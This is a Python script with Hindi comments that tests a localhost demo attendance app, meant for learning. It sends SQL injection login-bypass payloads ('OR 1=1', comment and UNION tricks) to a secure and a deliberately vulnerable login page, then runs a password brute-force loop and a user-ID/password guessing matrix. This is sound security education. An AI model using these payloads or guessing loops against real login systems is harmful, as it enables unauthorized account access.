"""
⚠️ सिर्फ़ सीखने के लिए — सिर्फ़ localhost पर अपने study-attendance-demo पर चलाएँ।
असली/लाइव किसी वेबसाइट पर कभी न चलाएँ।

यह स्क्रिप्ट एक साथ चलाती है:
  1) SQL Injection टेस्ट — secure (staff.php) बनाम vulnerable (vulnerable_login.php)
  2) Brute-force (password-only) टेस्ट — staff.php पर
  3) Credential-matrix (user_id + password दोनों अनजान) टेस्ट — staff.php पर

आख़िर में एक साफ़ summary टेबल दिखाती है।
"""
import requests
import time
import itertools

BASE = "http://localhost/study-attendance-demo"
SECURE_URL = f"{BASE}/staff.php"
VULNERABLE_URL = f"{BASE}/vulnerable-staff/vulnerable_login.php"

results = []  # (test_name, target, payload, outcome)

def is_fail(resp_text: str) -> bool:
    return "Invalid User Id or Password" in resp_text


def section(title):
    print("\n" + "=" * 60)
    print(title)
    print("=" * 60)


# ----------------------------------------------------------------
# 1) SQL Injection payloads
# ----------------------------------------------------------------
sqli_payloads = [
    ("Comment bypass",      "85164755' -- ",     "x"),
    ("OR 1=1 bypass",       "' OR '1'='1",       "x"),
    ("Union-style",         "' UNION SELECT 1,1,1 -- ", "x"),
    ("teacher1 comment",    "teacher1' -- ",     "x"),
]

section("1) SQL Injection — SECURE staff.php (bind_param)")
for name, uid, pwd in sqli_payloads:
    r = requests.post(SECURE_URL, data={"user_id": uid, "password": pwd})
    outcome = "❌ blocked (fail)" if is_fail(r.text) else "⚠️ BYPASSED!"
    print(f"[{name}] user_id='{uid}' -> {outcome}")
    results.append(("SQLi", "secure staff.php", name, outcome))

section("2) SQL Injection — VULNERABLE vulnerable_login.php (string concat)")
for name, uid, pwd in sqli_payloads:
    try:
        r = requests.post(VULNERABLE_URL, data={"user_id": uid, "password": pwd})
        outcome = "⚠️ BYPASSED!" if "LOGIN SUCCESS" in r.text else "❌ fail"
    except requests.exceptions.ConnectionError:
        outcome = "⚠️ फ़ाइल नहीं मिली (vulnerable-staff फ़ोल्डर चेक करें)"
    print(f"[{name}] user_id='{uid}' -> {outcome}")
    results.append(("SQLi", "vulnerable_login.php", name, outcome))

# ----------------------------------------------------------------
# 2) Brute-force (password-only, known user_id assumed)
# ----------------------------------------------------------------
section("3) Brute-force — password-only (user_id मान लिया: teacher1)")
password_list = ["123456", "password", "demo123", "admin123", "Nikhil@123"]
bf_found = None
start = time.time()
for pwd in password_list:
    r = requests.post(SECURE_URL, data={"user_id": "teacher1", "password": pwd})
    ok = not is_fail(r.text)
    print(f"trying '{pwd}' ... {'✅ SUCCESS' if ok else '❌ fail'}")
    if ok:
        bf_found = pwd
        break
outcome = f"मिल गया: '{bf_found}' ({time.time()-start:.2f}s)" if bf_found else "list में नहीं मिला"
results.append(("Brute-force (password-only)", "secure staff.php", "teacher1", outcome))

# ----------------------------------------------------------------
# 3) Credential matrix (user_id + password दोनों अनजान)
# ----------------------------------------------------------------
section("4) Credential Matrix — user_id + password दोनों अनजान")
user_id_guesses = ["admin", "staff1", "teacher1", "principal", "85164755"]
password_guesses = ["123456", "demo123", "admin123", "college123", "Nikhil@123"]
cm_found = None
start = time.time()
tried = 0
for uid, pwd in itertools.product(user_id_guesses, password_guesses):
    tried += 1
    r = requests.post(SECURE_URL, data={"user_id": uid, "password": pwd})
    if not is_fail(r.text):
        cm_found = (uid, pwd)
        break
outcome = (
    f"मिल गया: user_id='{cm_found[0]}' password='{cm_found[1]}' ({tried} कोशिशों में, {time.time()-start:.2f}s)"
    if cm_found else f"{tried} कोशिशों में कोई combination नहीं मिला"
)
print(outcome)
results.append(("Credential Matrix", "secure staff.php", f"{len(user_id_guesses)}x{len(password_guesses)}", outcome))

# ----------------------------------------------------------------
# Summary
# ----------------------------------------------------------------
section("📋 SUMMARY")
for test, target, payload, outcome in results:
    print(f"{test:30s} | {target:22s} | {payload:20s} | {outcome}")
